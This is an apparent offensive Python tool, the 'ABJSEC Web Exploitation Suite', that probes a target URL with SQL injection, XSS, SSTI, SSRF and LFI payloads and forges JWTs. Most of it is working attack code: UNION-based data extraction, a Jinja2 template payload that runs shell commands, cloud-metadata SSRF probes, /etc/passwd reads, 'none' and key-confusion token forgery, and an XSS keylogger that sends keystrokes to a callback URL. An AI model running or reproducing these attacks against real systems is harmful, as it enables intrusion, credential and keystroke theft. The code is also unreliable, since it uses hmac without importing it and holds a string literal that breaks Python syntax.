#!/usr/bin/env python3
# ============================================================
# ABJSEC Web Exploitation Suite
# SQLi, XSS, LFI, SSRF, SSTI, JWT, Upload, GraphQL
# ============================================================
import asyncio
import aiohttp
import json
import re
import base64
import hashlib
import urllib.parse
from typing import Dict, List, Optional, Set, Tuple
from dataclasses import dataclass

# ─── SQL Injection Engine ───
class SQLiEngine:
    def __init__(self, target_url: str, method: str = "GET"):
        self.target = target_url
        self.method = method
        self.session = None
    
    async def test_error_based(self, param: str) -> bool:
        """Test for error-based SQL injection"""
        payloads = [
            "'", "\"", "1'", "1\"", "1';",
            "' OR '1'='1", "\" OR \"1\"=\"1",
            "' UNION SELECT 1--", "\" UNION SELECT 1--",
            "' AND 1=1--", "' AND 1=2--",
        ]
        
        async with aiohttp.ClientSession() as session:
            for payload in payloads:
                params = {param: payload}
                try:
                    async with session.get(self.target, params=params, timeout=5) as resp:
                        text = await resp.text()
                        # Common SQL error signatures
                        errors = [
                            "SQL syntax", "mysql_fetch", "ORA-", "ORA-01756",
                            "Unclosed quotation", "Microsoft OLE DB", "ODBC",
                            "You have an error", "warning: mysql", "SQLite",
                            "PostgreSQL", "pg_query", "syntax error",
                            "unterminated quoted string", "SQLSTATE"
                        ]
                        for err in errors:
                            if err.lower() in text.lower():
                                print(f"  [+] SQLi vulnerable: {param}={payload} ({err})")
                                return True
                except:
                    pass
        return False
    
    async def test_time_based(self, param: str, sleep_seconds: int = 5) -> bool:
        """Test for time-based SQL injection"""
        payloads = [
            f"1' OR SLEEP({sleep_seconds})--",
            f"1' WAITFOR DELAY '0:0:{sleep_seconds}'--",
            f"1' AND SLEEP({sleep_seconds})--",
            f"' OR pg_sleep({sleep_seconds})--",
        ]
        
        async with aiohttp.ClientSession() as session:
            for payload in payloads:
                params = {param: payload}
                try:
                    start = asyncio.get_event_loop().time()
                    async with session.get(self.target, params=params, timeout=sleep_seconds + 2) as resp:
                        elapsed = asyncio.get_event_loop().time() - start
                        if elapsed >= sleep_seconds * 0.8:
                            print(f"  [+] Time-based SQLi: {param} ({elapsed:.1f}s delay)")
                            return True
                except asyncio.TimeoutError:
                    print(f"  [+] Time-based SQLi: {param} (timeout)")
                    return True
                except:
                    pass
        return False
    
    async def extract_data(self, param: str, technique: str = "union") -> List[str]:
        """Extract database data via SQL injection"""
        results = []
        
        if technique == "union":
            # Determine column count
            for i in range(1, 20):
                payload = f"1' ORDER BY {i}--"
                params = {param: payload}
                async with aiohttp.ClientSession() as session:
                    async with session.get(self.target, params=params) as resp:
                        text = await resp.text()
                        if "error" in text.lower() or "warning" in text.lower():
                            columns = i - 1
                            print(f"  [*] Column count: {columns}")
                            
                            # Extract version
                            for version_payload in [
                                "' UNION SELECT " + ",".join(["NULL"] * columns).replace("NULL", "@@version", 1) + "--",
                                "' UNION SELECT " + ",".join(["NULL"] * columns).replace("NULL", "version()", 1) + "--",
                                "' UNION SELECT " + ",".join(["NULL"] * columns).replace("NULL", "sqlite_version()", 1) + "--",
                            ]:
                                params = {param: version_payload}
                                async with session.get(self.target, params=params) as resp2:
                                    text2 = await resp2.text()
                                    # Look for version pattern in response
                                    version_match = re.search(r'\d+\.\d+\.\d+', text2)
                                    if version_match:
                                        results.append(f"Version: {version_match.group()}")
                            break
        
        return results

# ─── XSS Engine ───
class XSSEngine:
    def __init__(self, target_url: str):
        self.target = target_url
        self.payloads = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "javascript:alert(1)",
            "\"><script>alert(1)</script>",
            "'-alert(1)-'",
            "\";alert(1);//",
            "<scr<script>ipt>alert(1)</scr</script>ipt>",
            "{{constructor.constructor('alert(1)')()}}",  # SSTI XSS
            "${7*7}",
        ]
    
    async def scan(self, params: List[str]) -> List[Dict]:
        """Scan for XSS vulnerabilities"""
        findings = []
        
        async with aiohttp.ClientSession() as session:
            for param in params:
                for payload in self.payloads[:5]:  # First 5 payloads
                    data = {param: payload}
                    try:
                        async with session.get(self.target, params=data, timeout=5) as resp:
                            text = await resp.text()
                            if payload in text:
                                finding = {
                                    'param': param,
                                    'payload': payload,
                                    'type': 'reflected',
                                    'url': str(resp.url)
                                }
                                findings.append(finding)
                                print(f"  [+] XSS: {param}={payload[:40]}...")
                                break
                    except:
                        pass
        
        return findings
    
    async def generate_keylogger(self, callback_url: str) -> str:
        """Generate XSS keylogger payload"""
        js_code = f"""
        <script>
        document.onkeypress = function(e) {{
            var xhr = new XMLHttpRequest();
            xhr.open('POST', '{callback_url}', true);
            xhr.setRequestHeader('Content-Type', 'application/json');
            xhr.send(JSON.stringify({{key: String.fromCharCode(e.which)}}));
        }};
        </script>
        """
        return js_code

# ─── JWT Attack Engine ───
class JWTEngine:
    @staticmethod
    def decode(token: str) -> Dict:
        """Decode JWT without verification"""
        parts = token.split('.')
        if len(parts) != 3:
            return {'error': 'Invalid JWT format'}
        
        # Pad base64
        def b64decode(s):
            s = s + '=' * (4 - len(s) % 4)
            return base64.urlsafe_b64decode(s)
        
        try:
            header = json.loads(b64decode(parts[0]))
            payload = json.loads(b64decode(parts[1]))
            return {'header': header, 'payload': payload, 'signature': parts[2]}
        except Exception as e:
            return {'error': str(e)}
    
    @staticmethod
    def attack_none_algorithm(token: str) -> Optional[str]:
        """JWT algorithm confusion: 'none' attack"""
        header = {"alg": "none", "typ": "JWT"}
        payload = JWTEngine.decode(token).get('payload', {})
        
        if 'error' in payload:
            return None
        
        # Create new token with 'none' algorithm
        def b64encode(data):
            return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b'=').decode()
        
        new_token = f"{b64encode(header)}.{b64encode(payload)}."
        return new_token
    
    @staticmethod
    def attack_hs256_rs256_confusion(token: str, public_key_pem: str) -> Optional[str]:
        """RS256 → HS256 algorithm confusion"""
        # If the server uses RS256 but accepts HS256 with the public key as HMAC secret
        header = {"alg": "HS256", "typ": "JWT"}
        payload = JWTEngine.decode(token).get('payload', {})
        
        if 'error' in payload:
            return None
        
        def b64encode(data):
            return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b'=').decode()
        
        header_b64 = b64encode(header)
        payload_b64 = b64encode(payload)
        message = f"{header_b64}.{payload_b64}"
        
        signature = hmac.new(public_key_pem.encode(), message.encode(), hashlib.sha256).digest()
        sig_b64 = base64.urlsafe_b64encode(signature).rstrip(b'=').decode()
        
        return f"{message}.{sig_b64}"
    
    @staticmethod
    def attack_kid_injection(token: str, command: str) -> Optional[str]:
        """KID (Key ID) injection — path traversal or SQLi"""
        decoded = JWTEngine.decode(token)
        if 'error' in decoded:
            return None
        
        header = decoded.get('header', {})
        payload = decoded.get('payload', {})
        
        # Inject path traversal in kid
        header['kid'] = f"../../../dev/stdin"  # Or "/dev/null" or SQLi
        # Alternative: command injection if kid is passed to a system command
        
        def b64encode(data):
            return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b'=').decode()
        
        new_token = f"{b64encode(header)}.{b64encode(payload)}.{decoded.get('signature', '')}"
        return new_token

# ─── SSRF Engine ───
class SSRFEngine:
    def __init__(self, target_url: str):
        self.target = target_url
    
    async def test_ssrf(self, param: str) -> bool:
        """Test for SSRF vulnerability"""
        # Cloud metadata endpoints
        cloud_urls = [
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/user-data/",
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            "http://100.100.100.200/latest/meta-data/",  # Alibaba
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://169.254.169.254/",
        ]
        
        async with aiohttp.ClientSession() as session:
            for cloud_url in cloud_urls:
                params = {param: cloud_url}
                try:
                    async with session.get(self.target, params=params, timeout=5) as resp:
                        text = await resp.text()
                        if any(x in text for x in ["ami-id", "instance-id", "public-keys", "meta-data"]):
                            print(f"  [+] SSRF: {param}={cloud_url}")
                            print(f"  [+] Cloud metadata accessible!")
                            return True
                except:
                    pass
        return False
    
    async def blind_ssrf(self, callback_url: str, param: str) -> bool:
        """Test blind SSRF with callback"""
        params = {param: callback_url}
        async with aiohttp.ClientSession() as session:
            try:
                async with session.get(self.target, params=params, timeout=5) as resp:
                    # If we receive a callback on our server, SSRF confirmed
                    print(f"  [*] SSRF probe sent to {callback_url}")
                    return True
            except:
                pass
        return False

# ─── SSTI Engine ───
class SSTIEngine:
    def __init__(self, target_url: str):
        self.target = target_url
    
    async def test_ssti(self, param: str) -> Dict:
        """Test for SSTI vulnerabilities in various template engines"""
        results = {'vulnerable': False, 'engine': None, 'rce': False}
        
        payloads = {
            'jinja2': ['{{7*7}}', '{{7*'7'}}', '{{config}}'],
            'twig': ['{{7*7}}', '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}'],
            'smarty': ['{$smarty.version}', '{7*7}', '{php}echo 42;{/php}'],
            'freemarker': ['${7*7}', '${7*7}', '<#assign ex="freemarker.template.utility.Execute"?new()> ${ex("id")}'],
            'velocity': ['#set($x=7*7)$x', '#set($e="exec")$e("id")'],
            'python': ['{{7*7}}', '{% if 1==1 %}YES{% endif %}'],
            'java': ['${7*7}', '#{7*7}'],
            'ruby': ['<%= 7*7 %>'],
            'go': ['{{.}}'],
        }
        
        async with aiohttp.ClientSession() as session:
            for engine, engine_payloads in payloads.items():
                for payload in engine_payloads:
                    params = {param: payload}
                    try:
                        async with session.get(self.target, params=params, timeout=5) as resp:
                            text = await resp.text()
                            
                            if '49' in text and payload == '{{7*7}}':
                                results['vulnerable'] = True
                                results['engine'] = engine
                                print(f"  [+] SSTI ({engine}): {param}={payload}")
                                
                                # Try RCE
                                if engine == 'jinja2':
                                    rce_payload = "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}"
                                    params = {param: rce_payload}
                                    async with session.get(self.target, params=params) as resp2:
                                        text2 = await resp2.text()
                                        if 'uid=' in text2:
                                            results['rce'] = True
                                            print(f"  [!!] RCE via SSTI: {engine}")
                                break
                    except:
                        pass
        
        return results

# ─── Main Web Exploit Engine ───
class WebExploitEngine:
    def __init__(self, target_url: str):
        self.target = target_url
        self.parsed = urllib.parse.urlparse(target_url)
    
    async def full_scan(self):
        """Run all web exploitation scans"""
        print(f"\n{'='*60}")
        print(f"  ABJSEC Web Exploitation: {self.target}")
        print(f"{'='*60}\n")
        
        # Extract parameters from URL
        params = []
        if self.parsed.query:
            for param in self.parsed.query.split('&'):
                if '=' in param:
                    params.append(param.split('=')[0])
        
        if not params:
            params = ['id', 'page', 'file', 'url', 'search', 'q', 's', 'cat', 'dir']
        
        print("[*] Parameters to test:", ', '.join(params))
        
        # SQLi
        print("\n[*] Testing SQL Injection...")
        sqli = SQLiEngine(self.target)
        for param in params[:3]:
            await sqli.test_error_based(param)
            await sqli.test_time_based(param)
        
        # XSS
        print("\n[*] Testing XSS...")
        xss = XSSEngine(self.target)
        await xss.scan(params[:3])
        
        # SSTI
        print("\n[*] Testing SSTI...")
        ssti = SSTIEngine(self.target)
        for param in params[:3]:
            await ssti.test_ssti(param)
        
        # SSRF
        print("\n[*] Testing SSRF...")
        ssrf = SSRFEngine(self.target)
        for param in params[:3]:
            await ssrf.test_ssrf(param)
        
        # LFI
        print("\n[*] Testing LFI...")
        for param in params[:3]:
            for file_path in ['/etc/passwd', '/windows/win.ini', '/etc/hosts']:
                params_dict = {param: file_path}
                async with aiohttp.ClientSession() as session:
                    async with session.get(self.target, params=params_dict) as resp:
                        text = await resp.text()
                        if 'root:' in text or 'boot loader' in text or 'localhost' in text:
                            print(f"  [+] LFI: {param}={file_path}")

async def main():
    import argparse
    parser = argparse.ArgumentParser(description="ABJSEC Web Exploitation Suite")
    parser.add_argument('--url', required=True, help='Target URL')
    parser.add_argument('--action', choices=['full', 'sqli', 'xss', 'jwt', 'ssti', 'ssrf'],
                       default='full')
    parser.add_argument('--jwt', help='JWT token to attack')
    
    args = parser.parse_args()
    
    if args.action == 'jwt' and args.jwt:
        decoded = JWTEngine.decode(args.jwt)
        print(f"[*] Decoded JWT: {json.dumps(decoded, indent=2)}")
        
        none_token = JWTEngine.attack_none_algorithm(args.jwt)
        if none_token:
            print(f"[+] 'none' algorithm token: {none_token}")
    else:
        engine = WebExploitEngine(args.url)
        await engine.full_scan()

if __name__ == "__main__":
    asyncio.run(main())